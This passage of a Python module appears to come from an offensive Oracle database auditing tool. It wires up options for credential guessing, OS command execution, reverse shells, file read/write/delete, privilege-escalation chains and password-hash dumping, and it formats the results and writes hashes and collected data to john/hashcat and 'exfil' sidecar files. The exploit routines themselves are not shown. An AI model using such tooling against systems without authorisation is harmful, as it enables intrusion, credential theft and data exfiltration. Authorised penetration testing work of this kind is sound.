                    partial_state=partial_state,
                    host=host,
                    port=port,
                    protocol=selected_protocol,
                    insecure=insecure,
                    listener_dump=False,
                    nne_check=nne_check,
                    show_pdbs=show_pdbs,
                    show_users=show_users,
                    show_roles=show_roles,
                    show_privs=show_privs,
                    show_schemas=show_schemas,
                    show_tables=show_tables,
                    schema=schema,
                    table=table,
                    dump_rows=dump_rows,
                    dump_limit=dump_limit,
                    query=query,
                    privesc_check=privesc_check,
                    privesc_chain=privesc_chain,
                    exec_cmd=exec_cmd,
                    exec_method=exec_method,
                    reverse_shell=reverse_shell,
                    reverse_shell_type=reverse_shell_type,
                    fs_mode=fs_mode,
                    os_read=os_read,
                    os_write=os_write,
                    download=download,
                    delete=delete,
                    wallet_search=wallet_search,
                    hashes=hashes,
                    sensitive_scan=sensitive_scan,
                    dblink_check=dblink_check,
                    discover=discover,
                    discover_time=discover_time,
                    discover_max_bytes=discover_max_bytes,
                    discovery_started_at=discovery_started_at,
                    discover_implicit_dump=discover_implicit_dump,
                    **(
                        {
                            "discover_ctx": discover_ctx,
                            "discovery_proof": record,
                            "on_discovery_ready": lambda metadata: _emit_oracle_discovery_prefix(
                                record, discover_ctx, metadata
                            ),
                        }
                        if discover_ctx is not None
                        else {}
                    ),
                )
            except NestedSchedulerCancelled as exc:
                reason = str(exc).strip() or "cancelled"
                finalize = partial_state.get("interrupted")
                if callable(finalize):
                    data = finalize(reason)
                else:
                    data = {"error": reason, "partial": True, "cancelled": True, "operational_failure": True}
            except Exception as exc:
                data = {"error": normalize_oracle_error(exc), "partial": True}
            if listener_dump:
                data["listener_dump"] = record["listener_dump"]
            record.update(data)
            record.update(
                {
                    "timestamp": utc_now_iso(),
                    "elapsed_ms": int((time.monotonic() - started) * 1000),
                    "error": data.get("error"),
                }
            )
            return record
        except OracleDependencyError:
            raise
        except NestedSchedulerCancelled:
            raise
        except Exception as exc:
            last_error = normalize_oracle_error(exc)
            if attempt >= attempts - 1:
                break
            time.sleep(_retry_delay(attempt))
        finally:
            for _proof, retained in selected_client_handoff:
                close_quietly(retained)
            if active_client_owned and active_client is not None:
                active_client.close()
            if client is not None and (not active_client_owned or client is not active_client):
                client.close()

    record.update(
        {"timestamp": utc_now_iso(), "status": "fail", "is_oracle": False, "error": last_error or "connection failed"}
    )
    return record


def _audit_oracle_host_stage(
    host: str,
    port: int,
    timeout: float,
    retries: int,
    *,
    protocol: str,
    service: str | None,
    sid: str | None,
    service_list: str | None = None,
    sid_list: str | None = None,
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
    credential_candidates: list[dict[str, Any]],
    as_sysdba: bool,
    listener_dump: bool = False,
    nne_check: bool = False,
    show_pdbs: bool,
    show_users: bool,
    show_roles: bool,
    show_privs: bool,
    show_schemas: bool,
    show_tables: bool,
    schema: str | None,
    table: str | None,
    dump_rows: bool,
    dump_limit: int | None,
    query: str | None,
    privesc_check: bool,
    privesc_chain: bool,
    exec_cmd: str | None,
    exec_method: str,
    reverse_shell: str | None,
    reverse_shell_type: str,
    fs_mode: str = "auto",
    os_read: str | None,
    os_write: str | None,
    download: str | None,
    delete: str | None,
    wallet_search: bool,
    hashes: bool,
    sensitive_scan: bool,
    dblink_check: bool,
    show_pdbs_limit: int | None = None,
    show_users_limit: int | None = None,
    show_schemas_limit: int | None = None,
    show_tables_limit: int | None = None,
    run_deep_checks: bool,
    debug: bool,
    debug_emit: Callable[[str], None] | None,
    lifecycle_state: dict[str, Any] | None = None,
    discover: bool = False,
    discover_time: float | None = None,
    discover_max_bytes: int | None = None,
    discovery_started_at: float | None = None,
    discover_implicit_dump: bool = False,
    discover_ctx: Any | None = None,
) -> dict[str, Any]:
    started = time.monotonic()
    record = _audit_oracle_host(
        host,
        port,
        timeout,
        retries,
        protocol=protocol,
        service=service,
        sid=sid,
        service_list=service_list,
        sid_list=sid_list,
        wallet=wallet,
        ssl_server_dn=ssl_server_dn,
        insecure=insecure,
        credential_candidates=credential_candidates,
        as_sysdba=as_sysdba,
        listener_dump=listener_dump,
        nne_check=nne_check,
        show_pdbs=show_pdbs if run_deep_checks else False,
        show_users=show_users if run_deep_checks else False,
        show_roles=show_roles if run_deep_checks else False,
        show_privs=show_privs if run_deep_checks else False,
        show_schemas=show_schemas if run_deep_checks else False,
        show_tables=show_tables if run_deep_checks else False,
        schema=schema,
        table=table,
        dump_rows=dump_rows if run_deep_checks else False,
        dump_limit=dump_limit if run_deep_checks else None,
        query=query if run_deep_checks else None,
        privesc_check=privesc_check if run_deep_checks else False,
        privesc_chain=privesc_chain if run_deep_checks else False,
        exec_cmd=exec_cmd if run_deep_checks else None,
        exec_method=exec_method,
        reverse_shell=reverse_shell if run_deep_checks else None,
        reverse_shell_type=reverse_shell_type,
        fs_mode=fs_mode,
        os_read=os_read if run_deep_checks else None,
        os_write=os_write if run_deep_checks else None,
        download=download if run_deep_checks else None,
        delete=delete if run_deep_checks else None,
        wallet_search=wallet_search if run_deep_checks else False,
        hashes=hashes if run_deep_checks else False,
        sensitive_scan=sensitive_scan if run_deep_checks else False,
        dblink_check=dblink_check if run_deep_checks else False,
        probe_state=lifecycle_state,
        discover=bool(discover) and run_deep_checks,
        discover_time=discover_time,
        discover_max_bytes=discover_max_bytes,
        discovery_started_at=discovery_started_at,
        discover_implicit_dump=discover_implicit_dump,
        **({"discover_ctx": discover_ctx} if discover_ctx is not None and discover and run_deep_checks else {}),
    )
    record["show_pdbs_limit"] = show_pdbs_limit if run_deep_checks else None
    record["show_users_limit"] = show_users_limit if run_deep_checks else None
    record["show_schemas_limit"] = show_schemas_limit if run_deep_checks else None
    record["show_tables_limit"] = show_tables_limit if run_deep_checks else None
    status = str(record.get("status") or "fail")
    is_oracle = bool(record.get("is_oracle"))
    attempts = max(1, int(retries) + 1)
    elapsed_ms = int((time.monotonic() - started) * 1000)
    telemetry = StageTelemetryBuilder(host=host, port=port, attempts=attempts, debug=debug, debug_emit=debug_emit)
    detect_result = "ok" if is_oracle else ("error" if status == "fail" else "skip")
    detect_error = str(record.get("error") or "") if detect_result == "error" else None
    telemetry.stage(_STAGE_DETECT_PROTOCOL, detect_result, detect_error, 0)
    auth_ok_statuses = _ORACLE_DEEP_STATUSES.union(
        {"auth_required", "account_locked", "account_expired", "invalid_credentials"}
    )
    auth_result = "ok" if is_oracle and status in auth_ok_statuses else detect_result
    auth_error = detect_error if auth_result == "error" else None
    if record.get("cancelled") and record.get("cancelled_phase") == "auth":
        auth_result = "error"
        auth_error = str(record.get("error") or "cancelled")
    telemetry.stage(_STAGE_AUTH_INFERENCE, auth_result, auth_error, 0)
    if record.get("cancelled") and record.get("cancelled_phase") != "data":
        reason = str(record.get("error") or "cancelled")
        telemetry.stage(_STAGE_ACCESS_CAPABILITIES, "skip", reason, 0)
        telemetry.stage(_STAGE_DATA, "skip", reason, 0)
    elif run_deep_checks and status in _ORACLE_DEEP_STATUSES:
        telemetry.stage(_STAGE_ACCESS_CAPABILITIES, "ok", None, 0)
        data_error = str(record.get("error") or "") or None
        telemetry.stage(_STAGE_DATA, "error" if data_error else "ok", data_error, elapsed_ms)
    else:
        telemetry.stage(_STAGE_ACCESS_CAPABILITIES, "skip", "deep checks disabled", 0)
        telemetry.stage(_STAGE_DATA, "skip", "deep checks disabled", 0)
    durations = {str(item.get("stage_name") or ""): int(item.get("duration_ms") or 0) for item in telemetry.stages}
    for target in record.get("listener_targets") or []:
        if isinstance(target, dict) and target.get("auth_required_reason"):
            telemetry.debug(
                f"oracle listener auth protocol={target.get('protocol')} service={target.get('service')} "
                f"sid={target.get('sid')} reason={target['auth_required_reason']}"
            )
    for field, evidence in as_dict(record.get("capability_evidence")).items():
        if isinstance(evidence, dict) and evidence.get("state") != "not_requested":
            telemetry.debug(
                f"oracle capability field={field} state={evidence.get('state')} scope={evidence.get('scope')} "
                f"complete={evidence.get('complete')} reason={evidence.get('error')}"
            )
    telemetry.debug(
        f"stage_timing_summary status={status} attempts=1/{attempts} "
        f"detect_ms={durations.get(_STAGE_DETECT_PROTOCOL, 0)} "
        f"auth_ms={durations.get(_STAGE_AUTH_INFERENCE, 0)} "
        f"capabilities_ms={durations.get(_STAGE_ACCESS_CAPABILITIES, 0)} "
        f"data_ms={durations.get(_STAGE_DATA, 0)} total_ms={elapsed_ms}"
    )
    return telemetry.attach(record, status=status, total_ms=elapsed_ms)


def _caps_suffix(record: dict[str, Any]) -> str:
    parts: list[str] = []
    if record.get("con_name"):
        parts.append(f"(con:{record.get('con_name')})")
    if record.get("server_version"):
        parts.append(f"(version:{record.get('server_version')})")
    return f" {' '.join(parts)}" if parts else ""


def _emit_oracle_discovery_prefix(record: dict[str, Any], ctx: Any, metadata: dict[str, Any]) -> None:
    emit = getattr(ctx, "live_emit", None)
    if not callable(emit) or record.get("_oracle_credentials_live_emitted"):
        return
    record.update(metadata)
    lines = _format_credential_attempts_records(record, "txt")
    selected = _format_record(record, "txt")
    if selected:
        lines.append(selected)
    if lines:
        emit(lines)
        record["_oracle_credentials_live_emitted"] = True


def _format_detect_record(record: dict[str, Any], output_format: str) -> str:
    auth_required = record.get("auth_required")
    auth_required_text = "True" if auth_required is True else "False" if auth_required is False else "unknown"
    if output_format == "json":
        return json.dumps(
            {
                "timestamp": record.get("timestamp"),
                "type": "detect",
                "service": "oracle",
                "host": record.get("host"),
                "port": record.get("port"),
                "detected": bool(record.get("is_oracle")),
                "auth_required": auth_required,
                "transport_mode": record.get("transport_mode"),
                "connect_service": record.get("connect_service"),
                "connect_sid": record.get("connect_sid"),
                "server_version": record.get("server_version"),
            },
            ensure_ascii=False,
        )
    target = record.get("connect_service") or record.get("connect_sid") or "-"
    target_key = "service" if record.get("connect_service") else "sid" if record.get("connect_sid") else "target"
    return f"{_nxc_prefix(record)} [*] Oracle Database (auth required:{auth_required_text}) (transport:{record.get('transport_mode') or '-'}) ({target_key}:{target})"


def _format_record(record: dict[str, Any], output_format: str) -> str:
    if output_format == "json":
        return json.dumps(record, ensure_ascii=False)
    if record.get("_oracle_credentials_live_emitted"):
        return ""
    prefix = _nxc_prefix(record)
    status = str(record.get("status") or "fail")
    credential_attempts = record.get("credential_attempts")
    has_attempt_details = isinstance(credential_attempts, list) and bool(credential_attempts)
    if status == "open_no_auth":
        return ""
    if status in {"valid_credentials", "weak_default_creds"}:
        if has_attempt_details:
            return ""
        user = str(record.get("effective_username") or record.get("provided_username") or "-")
        secret = record.get("provided_password")
        secret_text = "<empty>" if secret == "" else str(secret or "")
        marker = "[+]"
        return f"{prefix} {marker} {user}:{secret_text}{_caps_suffix(record)}"
    if status == "auth_required":
        return ""
    if status in {"account_locked", "account_expired"}:
        return ""
    if status == "invalid_credentials":
        if has_attempt_details:
            return ""
        user = str(record.get("provided_username") or "-")
        secret = record.get("provided_password")
        secret_text = "<empty>" if secret == "" else str(secret or "")
        return f"{prefix} [-] {status} {user}:{secret_text}"
    err = _clip(str(record.get("error") or "connection failed"), 120)
    return f"{prefix} [!] connection failed err={err}"


def _format_credential_attempts_records(record: dict[str, Any], output_format: str) -> list[str]:
    attempts = record.get("credential_attempts")
    if (
        output_format != "txt"
        or record.get("_oracle_credentials_live_emitted")
        or not isinstance(attempts, list)
        or not attempts
    ):
        return []

    inconclusive = sum(
        1
        for attempt in attempts
        if isinstance(attempt, dict) and (attempt.get("ok") is None or attempt.get("credential_state") == "unverified")
    )
    prefix = _nxc_prefix(record)
    selected_username = record.get("effective_username")
    selected_password = record.get("provided_password")
    lines: list[str] = []
    for attempt in attempts:
        if not isinstance(attempt, dict):
            continue
        state = attempt.get("credential_state")
        if attempt.get("ok") is None or state == "unverified":
            continue
        username = str(attempt.get("username") or "-")
        password = attempt.get("password")
        password_text = "<empty>" if password == "" else str(password or "")
        if bool(attempt.get("ok")):
            selected = attempt.get("username") == selected_username and password == selected_password
            suffix = _caps_suffix(record) if selected else ""
            lines.append(f"{prefix} [+] {username}:{password_text}{suffix}")
        else:
            lines.append(f"{prefix} [-] {username}:{password_text}")
    if inconclusive:
        lines.append(f"{prefix} [*] {inconclusive} credential check(s) inconclusive; see --debug/JSON")
    return lines


def _limited_detail(
    record: dict[str, Any],
    field: str,
    limit_field: str,
    title: str,
    formatter: Callable[[Any], str],
    output_format: str,
) -> list[str]:
    rows = record.get(field)
    if not isinstance(rows, list) or not rows:
        return []
    raw_limit = record.get(limit_field)
    limit = raw_limit if isinstance(raw_limit, int) and not isinstance(raw_limit, bool) else None
    displayed = limit_sequence(rows, limit)
    meta = limit_metadata(rows, limit)
    if output_format == "json":
        return [
            json.dumps(
                {
                    "timestamp": record.get("timestamp"),
                    "type": field,
                    "service": "oracle",
                    "host": record.get("host"),
                    "port": record.get("port"),
                    field: displayed,
                    f"{field}_shown": meta["shown"],
                    f"{field}_limit": meta["limit"],
                    f"{field}_truncated": meta["truncated"],
                },
                ensure_ascii=False,
            )
        ]
    prefix = _nxc_prefix(record)
    header = f"{prefix} [*] {title}"
    if meta["truncated"]:
        header = f"{prefix} [*] {title} (showing:{meta['shown']} of {meta['total']})"
    return [header] + [f"{prefix} {formatter(item)}" for item in displayed]


def _discovery_query_preview(row: Any) -> str:
    """Keep the existing short query preview without materializing disk cells."""
    prefix = ""
    chunks = iter_json_chunks(row, max_chars=512)
    try:
        for chunk in chunks:
            prefix += chunk[: 261 - len(prefix)]
            if len(prefix) >= 261:
                break
    finally:
        close = getattr(chunks, "close", None)
        if callable(close):
            close()
    return _clip(prefix, 260)


def _format_detail_records(record: dict[str, Any], output_format: str) -> list[str]:
    lines: list[str] = []
    listener_targets = record.get("listener_targets")
    listener_has_signal = isinstance(listener_targets, list) and any(
        row.get("status") in {"accepted", "available", "restricted", "unknown"} for row in listener_targets
    )
    if isinstance(listener_targets, list) and listener_targets and (record.get("is_oracle") or listener_has_signal):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "listener_targets",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "listener_targets": listener_targets,
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            existing = [row for row in listener_targets if row.get("status") in {"accepted", "available", "restricted"}]
            lines.append(f"{prefix} [*] Listener Targets (available:{len(existing)} total:{len(listener_targets)})")
            for row in listener_targets:
                target = (
                    f"service={row.get('service')}"
                    if row.get("service")
                    else f"sid={row.get('sid')}"
                    if row.get("sid")
                    else "target=-"
                )
                suffix = "" if not row.get("error") else f" err={_clip(str(row.get('error')), 90)}"
                lines.append(
                    f"{prefix} {target} protocol={row.get('protocol')} status={row.get('status')} exists={row.get('exists')}{suffix}"
                )
    if record.get("listener_dump"):
        value = record.get("listener_dump") or {}
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "listener_dump",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "listener_dump": value,
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            summary = as_dict(value.get("summary"))
            lines.append(f"{prefix} [*] Listener Dump")
            lines.append(
                f"{prefix} status_ok={value.get('status_ok')} services_ok={value.get('services_ok')} "
                f"password_protected={summary.get('password_protected')} restricted={summary.get('restricted')} "
                f"services={len(value.get('services') or [])} sids={len(value.get('sids') or [])}"
            )
            for service_name in value.get("services") or []:
                lines.append(f"{prefix} service={service_name}")
            for sid_name in value.get("sids") or []:
                lines.append(f"{prefix} sid={sid_name}")
    if record.get("nne_check"):
        value = record.get("nne_check") or {}
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "nne_check",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "nne_check": value,
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            reasons = ",".join(str(item) for item in value.get("reasons") or [])
            lines.append(f"{prefix} [*] NNE Check")
            lines.append(
                f"{prefix} status={value.get('status')} weak={value.get('weak')} "
                f"tcp={value.get('tcp_available')} tcps={value.get('tcps_available')} reasons={reasons or '-'}"
            )
    lines.extend(
        _limited_detail(
            record,
            "pdbs",
            "show_pdbs_limit",
            "PDBs",
            lambda row: f"name={row.get('name')} open_mode={row.get('open_mode')} restricted={row.get('restricted')}",
            output_format,
        )
    )
    lines.extend(
        _limited_detail(
            record,
            "users",
            "show_users_limit",
            "Users",
            lambda row: f"user={row.get('username') or row.get('user')} status={row.get('account_status', '-')}",
            output_format,
        )
    )
    lines.extend(
        _limited_detail(
            record,
            "schemas",
            "show_schemas_limit",
            "Schemas",
            lambda row: f"schema={row.get('schema_name') or row.get('owner')}",
            output_format,
        )
    )
    table_detail = _limited_detail(
        record,
        "tables",
        "show_tables_limit",
        "Tables",
        lambda row: f"{row.get('owner')}.{row.get('table_name')} rows={row.get('num_rows', '-')}",
        output_format,
    )
    grouped_rows: set[int] = set()
    grouped_rows_header = False
    dump_rows = record.get("rows")
    if output_format == "txt" and table_detail and isinstance(dump_rows, list) and dump_rows:
        prefix = _nxc_prefix(record)
        rows_by_table: dict[tuple[str, str], list[tuple[int, dict[str, Any]]]] = {}
        for index, row in enumerate(dump_rows):
            if isinstance(row, dict):
                rows_by_table.setdefault((str(row.get("schema")), str(row.get("table"))), []).append((index, row))
        lines.extend([table_detail[0], f"{prefix} [*] Dump Rows"])
        grouped_rows_header = True
        raw_tables = record.get("tables") or []
        raw_limit = record.get("show_tables_limit")
        shown_tables = limit_sequence(
            raw_tables, raw_limit if isinstance(raw_limit, int) and not isinstance(raw_limit, bool) else None
        )
        for table_line, table in zip(table_detail[1:], shown_tables, strict=False):
            lines.append(table_line)
            if not isinstance(table, dict):
                continue
            identity = (str(table.get("owner")), str(table.get("table_name")))
            for index, row in rows_by_table.get(identity, []):
                lines.append(
                    f"{prefix} {row.get('schema')}.{row.get('table')}:{_discovery_query_preview(row.get('row'))}"
                )
                grouped_rows.add(index)
    else:
        lines.extend(table_detail)
    if record.get("roles"):
        lines.extend(
            _limited_detail(
                record,
                "roles",
                "",
                "Roles",
                lambda row: f"role={row.get('granted_role')} admin={row.get('admin_option', '-')}",
                output_format,
            )
        )
    if record.get("privileges"):
        lines.extend(
            _limited_detail(
                record,
                "privileges",
                "",
                "Privileges",
                lambda row: " ".join(f"{k}={v}" for k, v in row.items()),
                output_format,
            )
        )
    if record.get("rows"):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "rows",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "rows": record.get("rows"),
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            if not grouped_rows_header:
                lines.append(f"{prefix} [*] Dump Rows")
            for index, row in enumerate(record.get("rows") or []):
                if index in grouped_rows:
                    continue
                lines.append(
                    f"{prefix} {row.get('schema')}.{row.get('table')}:{_discovery_query_preview(row.get('row'))}"
                )
    if record.get("query_rows"):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "query",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "rows": record.get("query_rows"),
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            lines.append(f"{prefix} [*] Query")
            for row in record.get("query_rows") or []:
                shown = (
                    _discovery_query_preview(row)
                    if isinstance(record.get("content_discovery"), dict)
                    else _clip(json.dumps(row, ensure_ascii=False, separators=(",", ":")), 260)
                )
                lines.append(f"{prefix} {shown}")
    if record.get("privesc_findings"):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "privesc",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "findings": record.get("privesc_findings"),
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            lines.append(f"{prefix} [*] PrivEsc Check")
            for item in record.get("privesc_findings") or []:
                marker = "[!]" if item.get("result") is True else "[-]" if item.get("result") is False else "[*]"
                suffix = "" if item.get("error") is None else f" err={_clip(str(item.get('error')), 100)}"
                lines.append(f"{prefix} {marker} {item.get('severity')} - {item.get('title')}{suffix}")
    if record.get("privesc_chain"):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "privesc_chain",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "chain": record.get("privesc_chain"),
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            lines.append(f"{prefix} [*] PrivEsc Chain")
            for item in record.get("privesc_chain") or []:
                lines.append(f"{prefix} [!] {item.get('severity')} - {item.get('path')} {item.get('description')}")
    if record.get("privesc_chain_executed"):
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": "privesc_chain_executed",
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        "chain": record.get("privesc_chain_executed"),
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            lines.append(f"{prefix} [*] PrivEsc Chain Execution")
            for item in record.get("privesc_chain_executed") or []:
                result = as_dict(item.get("result"))
                method = item.get("method") or result.get("method") or item.get("procedure") or "-"
                status = "ok" if item.get("ok") is True else "fail" if item.get("ok") is False else "unknown"
                evidence = (
                    result.get("output") or item.get("evidence") or item.get("error") or result.get("error") or "-"
                )
                lines.append(
                    f"{prefix} [!] path={item.get('path')} method={method} status={status} "
                    f"evidence={_clip(str(evidence), 120)}"
                )
    for field, title in (
        ("exec_result", "Exec Result"),
        ("file_results", "File Results"),
        ("wallet_findings", "Wallet Findings"),
        ("hashes", "Password Hashes"),
        ("sensitive_findings", "Sensitive Metadata"),
        ("db_links", "Database Links"),
    ):
        value = record.get(field)
        if not value:
            continue
        if output_format == "json":
            lines.append(
                json.dumps(
                    {
                        "timestamp": record.get("timestamp"),
                        "type": field,
                        "service": "oracle",
                        "host": record.get("host"),
                        "port": record.get("port"),
                        field: value,
                    },
                    ensure_ascii=False,
                )
            )
        else:
            prefix = _nxc_prefix(record)
            lines.append(f"{prefix} [*] {title}")
            rows = value if isinstance(value, list) else [value]
            for item in rows:
                lines.append(f"{prefix} {_clip(json.dumps(item, ensure_ascii=False, separators=(',', ':')), 260)}")
    return lines


def _render_colored_oracle_line(console: Console, line: str) -> bool:
    if render_colored_marker_line(
        console,
        line,
        tag=_ORACLE_TAG,
        counts=(
            CountColorRule("PDBs", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("Users", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("Tables", "true_red", unknown_color="orange", zero_color="bright_green"),
        ),
        regexes=(
            RegexColorRule(r"\bauth required:unknown\b", "orange"),
            RegexColorRule(r"\d+ credential check\(s\) inconclusive", "orange"),
            RegexColorRule(r"\b(?:available|total):0\b", "bright_green"),
            RegexColorRule(r"\b(?:available|total):[1-9]\d*\b", "true_red"),
            RegexColorRule(r"\b(CRITICAL|HIGH|MEDIUM|LOW) - [^\n]+", "orange"),
            RegexColorRule(
                r"\b(service|sid|schema|user|role|name|open_mode|restricted|transport|version|status|weak|tcp|tcps|path|method|result|password_protected)=[^\s]+",
                "orange",
            ),
        ),
        extra_spans=discovery_color_spans,
    ):
        return True
    if line.startswith(_ORACLE_TAG) and "\t" in line:
        return render_tagged_detail_line(console, line, tag=_ORACLE_TAG, default_color="orange")
    return False


def _merge_stage2_record(detect_record: dict[str, Any], deep_record: dict[str, Any]) -> dict[str, Any]:
    return merge_stage_records(detect_record, deep_record)


def _oracle_sidecar_base(output_path: str) -> Path:
    path = Path(output_path)
    return path.with_suffix("") if path.suffix else path


def _append_unique_text(path: Path, line: str) -> None:
    if not line:
        return
    path.parent.mkdir(parents=True, exist_ok=True)
    existing: set[str] = set()
    if path.exists():
        existing = {item.rstrip("\n") for item in path.read_text(encoding="utf-8").splitlines()}
    if line in existing:
        return
    with path.open("a", encoding="utf-8") as fh:
        fh.write(line + "\n")


def _append_unique_jsonl(path: Path, payload: dict[str, Any]) -> None:
    line = json.dumps(payload, ensure_ascii=False, sort_keys=True)
    _append_unique_text(path, line)


def _write_oracle_sidecars(record: dict[str, Any], output_path: str | None) -> None:
    if not output_path:
        return
    base = _oracle_sidecar_base(output_path)
    paths = {
        "john": base.with_name(base.name + ".oracle.hashes.john"),
        "hashcat": base.with_name(base.name + ".oracle.hashes.hashcat"),
        "wallets": base.with_name(base.name + ".oracle.wallets.jsonl"),
        "files": base.with_name(base.name + ".oracle.files.jsonl"),
        "exfil": base.with_name(base.name + ".oracle.exfil.jsonl"),
    }
    sidecar_fields = (
        "hashes",
        "wallet_findings",
        "file_results",
        "rows",
        "query_rows",
        "sensitive_findings",
        "db_links",
        "exec_result",
        "privesc_chain_executed",
    )
    if not any(record.get(field) for field in sidecar_fields):
        return
    for path in paths.values():
        path.parent.mkdir(parents=True, exist_ok=True)
        path.touch(exist_ok=True)
    context = {
        "host": record.get("host"),
        "port": record.get("port"),
        "service": record.get("connect_service"),
        "sid": record.get("connect_sid"),
        "username": record.get("effective_username") or record.get("provided_username"),
        "timestamp": record.get("timestamp"),
    }
    for row in record.get("hashes") or []:
        if not isinstance(row, dict):
            continue
        username = str(row.get("name") or row.get("username") or "").strip()
        hash_value = str(row.get("spare4") or "").strip()
        if username and hash_value:
            _append_unique_text(paths["john"], f"{username}:{hash_value}")
            _append_unique_text(paths["hashcat"], f"{username}:{hash_value}")
        _append_unique_jsonl(paths["exfil"], {**context, "type": "hash", "row": row})
    for row in record.get("wallet_findings") or []:
        if isinstance(row, dict):
            _append_unique_jsonl(paths["wallets"], {**context, "type": "wallet", "row": row})
            _append_unique_jsonl(paths["files"], {**context, "type": "wallet", "row": row})
    for row in record.get("file_results") or []:
        if isinstance(row, dict):
            _append_unique_jsonl(paths["files"], {**context, "type": "file", "row": row})
    for field in ("rows", "query_rows", "sensitive_findings", "db_links", "exec_result", "privesc_chain_executed"):
        value = record.get(field)
        if not value:
            continue
        rows = value if isinstance(value, list) else [value]
        for row in rows:
            if isinstance(row, dict):
                _append_unique_jsonl(paths["exfil"], {**context, "type": field, "row": row})


__all__ = [
    "OracleAccountExpiredError",
    "OracleAccountLockedError",
    "OracleAuthError",
    "OracleClientError",
    "OracleServiceError",
    "_audit_oracle_host",
    "_audit_oracle_host_stage",
    "_credential_runs",
    "_target_candidates",
]


# Typed runner boundary -----------------------------------------------------
host_stage = _audit_oracle_host_stage
